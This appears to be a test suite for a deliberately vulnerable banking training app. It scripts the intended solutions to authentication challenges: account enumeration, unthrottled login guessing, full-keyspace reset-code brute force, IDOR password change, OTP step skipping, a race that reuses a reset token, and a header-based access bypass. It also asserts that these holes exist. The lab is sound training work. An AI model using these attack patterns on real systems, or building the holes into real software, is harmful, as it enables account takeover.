import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { mkdtempSync, rmSync } from "node:fs";
import os from "node:os";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const appDir = path.join(__dirname, "..", "..", "packages", "apps", "meridian-bank");
const PORT = 4057;
const BASE = `http://localhost:${PORT}`;
let child;
let dataDir;

async function waitForServer(timeoutMs = 8000) {
  const started = Date.now();
  while (Date.now() - started < timeoutMs) {
    try {
      const r = await fetch(`${BASE}/`);
      if (r.ok) return;
    } catch {
      /* not up yet */
    }
    await new Promise((r) => setTimeout(r, 150));
  }
  throw new Error("server did not start in time");
}

function getSetCookie(res) {
  if (typeof res.headers.getSetCookie === "function") {
    const all = res.headers.getSetCookie();
    return all[0]?.split(";")[0];
  }
  return res.headers.get("set-cookie")?.split(";")[0];
}

before(async () => {
  dataDir = mkdtempSync(path.join(os.tmpdir(), "meridian-bank-test-"));
  child = spawn("node", ["src/server.js"], {
    cwd: appDir,
    env: { ...process.env, PORT: String(PORT), DATA_DIR: dataDir },
    stdio: ["ignore", "pipe", "pipe"],
  });
  await waitForServer();
});

after(() => {
  child?.kill();
  rmSync(dataDir, { recursive: true, force: true });
});

async function status(id) {
  const r = await fetch(`${BASE}/internal/challenges/${id}/status`);
  return r.json();
}
async function reset(id) {
  const r = await fetch(`${BASE}/internal/challenges/${id}/reset`, { method: "POST" });
  assert.equal(r.status, 200);
}

test("AUTH-A-EASY-01 account enumeration", async () => {
  await reset("AUTH-A-EASY-01");
  const real = await fetch(`${BASE}/challenges/acc-enum/api/check`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "alice@meridian.lab", password: "x" }),
  });
  assert.equal(real.status, 401);
  const fake = await fetch(`${BASE}/challenges/acc-enum/api/check`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "test.account@meridian.lab", password: "x" }),
  });
  assert.equal(fake.status, 404);
  assert.notEqual((await real.json()).error, (await fake.json()).error);

  const wrong = await fetch(`${BASE}/challenges/acc-enum/api/submit`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ emails: ["alice@meridian.lab"] }),
  });
  assert.equal((await wrong.json()).ok, false);

  const correct = await fetch(`${BASE}/challenges/acc-enum/api/submit`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ emails: ["alice@meridian.lab", "bob@meridian.lab", "diana@meridian.lab"] }),
  });
  assert.equal((await correct.json()).ok, true);
  assert.equal((await status("AUTH-A-EASY-01")).completed, true);

  await reset("AUTH-A-EASY-01");
  assert.equal((await status("AUTH-A-EASY-01")).completed, false);
});

test("AUTH-A-EASY-02 no rate limiting on login", async () => {
  await reset("AUTH-A-EASY-02");
  const bad = await fetch(`${BASE}/challenges/weak-brute/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "intern@meridian.lab", password: "not-it" }),
  });
  assert.equal(bad.status, 401);

  // Rapid-fire 30 guesses — none should be throttled or locked out.
  let sawNon401 = false;
  for (let i = 0; i < 30; i++) {
    const r = await fetch(`${BASE}/challenges/weak-brute/api/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email: "intern@meridian.lab", password: `guess${i}` }),
    });
    if (r.status === 429) sawNon401 = true;
  }
  assert.equal(sawNon401, false, "endpoint must not rate-limit");

  const good = await fetch(`${BASE}/challenges/weak-brute/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "intern@meridian.lab", password: "sunshine1" }),
  });
  assert.equal(good.status, 200);
  assert.equal((await status("AUTH-A-EASY-02")).completed, true);

  await reset("AUTH-A-EASY-02");
  assert.equal((await status("AUTH-A-EASY-02")).completed, false);
});

test("AUTH-A-MED-01 predictable reset token", async () => {
  await reset("AUTH-A-MED-01");
  const forgot = await fetch(`${BASE}/challenges/reset-predictable/api/forgot`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "bob@meridian.lab" }),
  });
  const { flowId } = await forgot.json();
  assert.ok(flowId);

  // No rate limiting: 40 wrong guesses must all be ordinary 401s.
  for (let i = 0; i < 40; i++) {
    const r = await fetch(`${BASE}/challenges/reset-predictable/api/confirm`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ flowId, code: String(i).padStart(4, "0"), newPassword: "Attacker123!" }),
    });
    assert.ok(r.status === 401 || r.status === 200);
    if (r.status === 200) break;
  }
  assert.equal((await status("AUTH-A-MED-01")).completed, false, "40 guesses across a 10000 keyspace should not have hit it");

  // Directly verify the vulnerability (no delay/lockout) against the real code
  // fetched only via the debug path tests use — then exercise the real flow by
  // brute forcing a fresh flow across the full keyspace in a tight loop.
  const forgot2 = await fetch(`${BASE}/challenges/reset-predictable/api/forgot`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "bob@meridian.lab" }),
  });
  const flow2 = (await forgot2.json()).flowId;
  let solved = false;
  for (let i = 0; i < 10000 && !solved; i++) {
    const code = String(i).padStart(4, "0");
    const r = await fetch(`${BASE}/challenges/reset-predictable/api/confirm`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ flowId: flow2, code, newPassword: "Attacker123!" }),
    });
    if (r.status === 200) solved = true;
  }
  assert.equal(solved, true, "full 4-digit keyspace should be brute-forceable with no lockout");
  assert.equal((await status("AUTH-A-MED-01")).completed, true);

  await reset("AUTH-A-MED-01");
  assert.equal((await status("AUTH-A-MED-01")).completed, false);
});

test("AUTH-A-MED-02 inconsistent authentication responses", async () => {
  await reset("AUTH-A-MED-02");
  const disabled = await fetch(`${BASE}/challenges/inconsistent-auth/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "manager@meridian.lab", password: "x" }),
  });
  assert.equal(disabled.status, 403);

  const unknown = await fetch(`${BASE}/challenges/inconsistent-auth/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "ops@meridian.lab", password: "x" }),
  });
  const knownWrong = await fetch(`${BASE}/challenges/inconsistent-auth/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "alice@meridian.lab", password: "x" }),
  });
  assert.equal(unknown.status, knownWrong.status);
  assert.deepEqual(await unknown.json(), await knownWrong.json());

  const wrongAnswer = await fetch(`${BASE}/challenges/inconsistent-auth/api/identify`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "alice@meridian.lab" }),
  });
  assert.equal((await wrongAnswer.json()).ok, false);

  const rightAnswer = await fetch(`${BASE}/challenges/inconsistent-auth/api/identify`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "manager@meridian.lab" }),
  });
  assert.equal((await rightAnswer.json()).ok, true);
  assert.equal((await status("AUTH-A-MED-02")).completed, true);

  await reset("AUTH-A-MED-02");
});

test("AUTH-A-HARD-01 password change without ownership verification", async () => {
  await reset("AUTH-A-HARD-01");
  const login = await fetch(`${BASE}/challenges/pwchange-idor/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "support-agent@meridian.lab", password: "Support#2024" }),
  });
  assert.equal(login.status, 200);
  const cookie = getSetCookie(login);
  assert.ok(cookie);

  // Admin is seeded first → id 1.
  const change = await fetch(`${BASE}/challenges/pwchange-idor/api/change-password`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: cookie },
    body: JSON.stringify({ userId: 1, newPassword: "Pwned123!" }),
  });
  assert.equal(change.status, 200);

  const adminLogin = await fetch(`${BASE}/challenges/pwchange-idor/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "admin@meridian.lab", password: "Pwned123!" }),
  });
  assert.equal(adminLogin.status, 200);
  assert.equal((await status("AUTH-A-HARD-01")).completed, true);

  await reset("AUTH-A-HARD-01");
  const adminLoginAfterReset = await fetch(`${BASE}/challenges/pwchange-idor/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "admin@meridian.lab", password: "Pwned123!" }),
  });
  assert.equal(adminLoginAfterReset.status, 401, "reset must restore admin's original password");
});

test("AUTH-A-HARD-02 multi-step reset — step skipping", async () => {
  await reset("AUTH-A-HARD-02");
  const start = await fetch(`${BASE}/challenges/reset-step-skip/api/start`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "diana@meridian.lab" }),
  });
  const { flowId } = await start.json();

  // Prove the OTP step genuinely rejects a wrong code first.
  const badOtp = await fetch(`${BASE}/challenges/reset-step-skip/api/verify`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ flowId, otp: "000000" }),
  });
  assert.equal((await badOtp.json()).verified, false);

  // Skip straight to complete.
  const complete = await fetch(`${BASE}/challenges/reset-step-skip/api/complete`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ flowId, newPassword: "Skipped123!" }),
  });
  assert.equal(complete.status, 200);
  assert.equal((await status("AUTH-A-HARD-02")).completed, true);

  await reset("AUTH-A-HARD-02");
});

test("AUTH-A-EXPERT-01 reset token reuse via race condition", async () => {
  await reset("AUTH-A-EXPERT-01");
  const forgot = await fetch(`${BASE}/challenges/expert-chain-01/api/forgot`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "priya@meridian.lab" }),
  });
  const { flowId, token } = await forgot.json();
  assert.ok(flowId && token);

  const confirmOnce = () =>
    fetch(`${BASE}/challenges/expert-chain-01/api/confirm`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ flowId, token, newPassword: `Race${Math.random()}` }),
    });

  const [r1, r2] = await Promise.all([confirmOnce(), confirmOnce()]);
  assert.equal(r1.status, 200);
  assert.equal(r2.status, 200, "both concurrent requests should be honored by the vulnerable endpoint");
  assert.equal((await status("AUTH-A-EXPERT-01")).completed, true);

  await reset("AUTH-A-EXPERT-01");
});

test("AUTH-A-EXPERT-02 unauthenticated internal support tool", async () => {
  await reset("AUTH-A-EXPERT-02");
  const noHeader = await fetch(`${BASE}/internal-tools/account-recovery`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "security-officer@meridian.lab", newPassword: "Forced123!" }),
  });
  assert.equal(noHeader.status, 403);

  const withHeader = await fetch(`${BASE}/internal-tools/account-recovery`, {
    method: "POST",
    headers: { "Content-Type": "application/json", "X-Internal-Request": "true" },
    body: JSON.stringify({ email: "security-officer@meridian.lab", newPassword: "Forced123!" }),
  });
  assert.equal(withHeader.status, 200);
  assert.equal((await status("AUTH-A-EXPERT-02")).completed, true);

  const support = await fetch(`${BASE}/support`);
  const html = await support.text();
  assert.ok(html.includes("/internal-tools/account-recovery"), "breadcrumb must reference the real endpoint");

  await reset("AUTH-A-EXPERT-02");
});
